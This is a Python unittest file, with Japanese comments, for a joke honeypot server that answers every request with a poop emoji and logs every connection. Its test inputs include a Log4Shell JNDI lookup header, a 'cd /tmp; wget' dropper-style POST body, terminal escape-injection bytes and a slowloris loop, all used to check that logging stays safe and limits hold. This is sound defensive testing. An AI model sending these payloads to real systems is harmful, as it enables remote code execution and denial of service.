"""💩サーバーの動作確認: python3 -m unittest discover -s tests"""

import http.client
import json
import socket
import subprocess
import sys
import tempfile
import time
import unittest
import uuid
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SERVER = ROOT / "server" / "unko_server.py"
TIMEOUT = 1  # サーバーの無通信タイムアウト（秒）


def free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


class ServerTestBase(unittest.TestCase):
    extra_args: list = []

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.log = Path(cls.tmp.name) / "access.jsonl"
        cls.port = free_port()
        cls.proc = subprocess.Popen(
            [sys.executable, str(SERVER), "--host", "127.0.0.1", "--port", str(cls.port),
             "--log", str(cls.log), "--timeout", str(TIMEOUT), *cls.extra_args],
            stderr=subprocess.DEVNULL,
        )
        for _ in range(50):
            if cls.log.exists() and cls.log.stat().st_size:
                break
            time.sleep(0.1)
        time.sleep(0.1)

    @classmethod
    def tearDownClass(cls):
        cls.proc.terminate()
        cls.proc.wait(timeout=5)
        cls.tmp.cleanup()

    # ---- helpers -----------------------------------------------------
    def request(self, method, path, body=None, headers=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        conn.request(method, path, body=body, headers=headers or {})
        res = conn.getresponse()
        data = res.read()
        conn.close()
        return res, data

    def raw(self, payload: bytes, wait_close=True) -> bytes:
        with socket.create_connection(("127.0.0.1", self.port), timeout=5) as s:
            if payload:
                s.sendall(payload)
            chunks = []
            while wait_close:
                b = s.recv(1024)
                if not b:
                    break
                chunks.append(b)
            return b"".join(chunks)

    def records(self):
        return [json.loads(l) for l in self.log.read_text(encoding="utf-8").splitlines()]

    def find(self, pred, wait=3.0):
        deadline = time.time() + wait
        while time.time() < deadline:
            hits = [r for r in self.records() if pred(r)]
            if hits:
                return hits
            time.sleep(0.05)
        self.fail("record not found")

    def unique_path(self):
        return "/t-" + uuid.uuid4().hex


class UnkoServerTest(ServerTestBase):

    # ---- HTTP --------------------------------------------------------
    def test_every_path_returns_unko(self):
        for path in ["/", "/.env", "/wp-login.php", "/admin", "/.git/config"]:
            res, body = self.request("GET", path)
            self.assertEqual(res.status, 200)
            self.assertEqual(body.decode("utf-8"), "💩")
            self.assertEqual(len(body), 4)

    def test_any_method_returns_unko(self):
        for method in ["POST", "PUT", "DELETE", "PATCH", "OPTIONS", "PROPFIND"]:
            res, body = self.request(method, "/")
            self.assertEqual(res.status, 200, method)
            self.assertEqual(body.decode("utf-8"), "💩", method)

    def test_head_has_no_body(self):
        res, body = self.request("HEAD", "/")
        self.assertEqual(res.status, 200)
        self.assertEqual(body, b"")

    def test_requests_are_logged(self):
        path = self.unique_path() + "?x=1"
        self.request("GET", path)
        r = self.find(lambda r: r.get("path") == path)[0]
        self.assertEqual(r["type"], "request")
        self.assertEqual(r["ip"], "127.0.0.1")
        self.assertEqual(r["method"], "GET")
        self.assertEqual(r["dst_port"], self.port)
        self.assertEqual(r["unko"], 1)
        self.assertEqual(r["bytes"], 4)

    def test_all_headers_are_logged(self):
        path = self.unique_path()
        self.raw(
            f"GET {path} HTTP/1.1\r\nHost: x\r\nUser-Agent: ${{jndi:ldap://a/b}}\r\n"
            "X-Dup: 1\r\nX-Dup: 2\r\nConnection: close\r\n\r\n".encode()
        )
        r = self.find(lambda r: r.get("path") == path)[0]
        self.assertEqual(r["ua"], "${jndi:ldap://a/b}")
        self.assertIn(["X-Dup", "1"], r["headers"])
        self.assertIn(["X-Dup", "2"], r["headers"])

    def test_post_body_is_logged(self):
        path = self.unique_path()
        res, body = self.request("POST", path, body=b"cd /tmp; wget http://x/y.sh")
        self.assertEqual(body.decode("utf-8"), "💩")
        r = self.find(lambda r: r.get("path") == path)[0]
        self.assertEqual(r["body"], "cd /tmp; wget http://x/y.sh")
        self.assertFalse(r["body_truncated"])

    def test_large_body_is_truncated(self):
        path = self.unique_path()
        res, body = self.request("POST", path, body=b"A" * 20000)
        self.assertEqual(body.decode("utf-8"), "💩")
        r = self.find(lambda r: r.get("path") == path)[0]
        self.assertEqual(r["body_bytes"], 8192)
        self.assertEqual(r["body_declared"], 20000)
        self.assertTrue(r["body_truncated"])

    def test_binary_body_is_escaped(self):
        path = self.unique_path()
        self.request("POST", path, body=b"\x00\xff\xfe")
        r = self.find(lambda r: r.get("path") == path)[0]
        self.assertEqual(r["body"], "\x00\\xff\\xfe")

    def test_chunked_body_is_logged(self):
        path = self.unique_path()
        resp = self.raw(
            f"POST {path} HTTP/1.1\r\nHost: x\r\nTransfer-Encoding: chunked\r\n\r\n"
            "5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n".encode()
        )
        self.assertTrue(resp.endswith("💩".encode()))
        r = self.find(lambda r: r.get("path") == path)[0]
        self.assertEqual(r["body"], "hello world")
        self.assertTrue(r["body_chunked"])

    # ---- HTTP 以外 ----------------------------------------------------
    def test_tls_handshake_is_logged_as_raw(self):
        hello = b"\x16\x03\x01\x02\x00\x01\x00\x01\xfc\x03\x03" + bytes(range(32))
        resp = self.raw(hello)
        self.assertEqual(resp, "💩".encode())
        r = self.find(lambda r: r.get("type") == "raw" and r["raw_hex"].startswith("16030102"))[0]
        self.assertEqual(r["unko"], 1)

    def test_ssh_banner_is_logged_as_raw(self):
        self.raw(b"SSH-2.0-Go\r\n")
        self.find(lambda r: r.get("type") == "raw" and bytes.fromhex(r["raw_hex"]).startswith(b"SSH-2.0-Go"))

    def test_malformed_http_is_logged(self):
        self.raw(b"GET\r\n\r\n")
        r = self.find(lambda r: r.get("type") == "request" and r.get("status") == 400)[0]
        self.assertTrue(r["raw_hex"])

    def test_incomplete_http_is_logged(self):
        # 改行を送らずに居座る
        with socket.create_connection(("127.0.0.1", self.port), timeout=5) as s:
            s.sendall(b"GET /incomplete")
            time.sleep(TIMEOUT + 0.5)
        self.find(lambda r: r.get("reason") == "incomplete_http"
                  and bytes.fromhex(r["raw_hex"]) == b"GET /incomplete")

    # ---- 空の接続 -----------------------------------------------------
    def test_connect_and_close_is_logged(self):
        with socket.create_connection(("127.0.0.1", self.port), timeout=5) as s:
            src_port = s.getsockname()[1]
        self.find(lambda r: r.get("type") == "empty" and r["src_port"] == src_port
                  and r["reason"] == "closed")

    def test_connect_and_idle_is_logged(self):
        with socket.create_connection(("127.0.0.1", self.port), timeout=5) as s:
            src_port = s.getsockname()[1]
            time.sleep(TIMEOUT + 0.5)
        self.find(lambda r: r.get("type") == "empty" and r["src_port"] == src_port
                  and r["reason"] == "timeout")

    def test_server_survives_everything(self):
        self.raw(b"\x00" * 300)
        _, body = self.request("GET", "/")
        self.assertEqual(body.decode("utf-8"), "💩")

    # ---- セキュリティ -------------------------------------------------
    def test_log_is_ascii_only(self):
        # C1 制御文字 (0x9b = CSI) や ESC がそのままログに出ないこと
        path = self.unique_path()
        self.raw(f"GET {path} HTTP/1.1\r\nHost: x\r\nX-Evil: ".encode()
                 + b"\x9b31m\x1b[2J\r\nConnection: close\r\n\r\n")
        self.find(lambda r: r.get("path") == path)
        data = self.log.read_bytes()
        self.assertTrue(all(b < 0x80 for b in data))
        self.assertNotIn(b"\x1b", data)

    def test_server_header_does_not_leak_python_version(self):
        res, _ = self.request("GET", "/")
        self.assertEqual(res.getheader("Server"), "UnkoServer/1.0")


class LimitsTest(ServerTestBase):
    """攻撃的なクライアントに対する上限のテスト"""

    extra_args = ["--max-conn-seconds", "2", "--max-conns", "3"]

    def test_slowloris_is_killed(self):
        s = socket.create_connection(("127.0.0.1", self.port), timeout=5)
        s.sendall(b"GET /slow HTTP/1.1\r\n")
        start = time.time()
        closed_after = None
        try:
            for _ in range(20):  # 無通信タイムアウトより短い間隔で1バイトずつ送り続ける
                s.sendall(b"X")
                time.sleep(TIMEOUT * 0.6)
        except OSError:
            closed_after = time.time() - start
        s.close()
        self.assertIsNotNone(closed_after, "接続が切られなかった")
        self.assertLess(closed_after, 5)
        self.find(lambda r: r.get("killed") is True)

    def test_connection_limit(self):
        socks = [socket.create_connection(("127.0.0.1", self.port), timeout=5) for _ in range(3)]
        time.sleep(0.3)
        extra = socket.create_connection(("127.0.0.1", self.port), timeout=5)
        src_port = extra.getsockname()[1]
        self.find(lambda r: r.get("type") == "dropped" and r["src_port"] == src_port)
        for s in socks + [extra]:
            s.close()


class LogLimitTest(ServerTestBase):
    extra_args = ["--max-log-bytes", "2000"]

    def test_log_size_is_capped(self):
        for _ in range(30):
            self.request("GET", "/" + "a" * 100)
        time.sleep(0.2)
        recs = self.records()
        self.assertEqual(recs[-1]["type"], "log_full")
        self.assertLess(self.log.stat().st_size, 2200)
        # ログが埋まっても 💩 は配送し続ける
        _, body = self.request("GET", "/")
        self.assertEqual(body.decode("utf-8"), "💩")


if __name__ == "__main__":
    unittest.main()
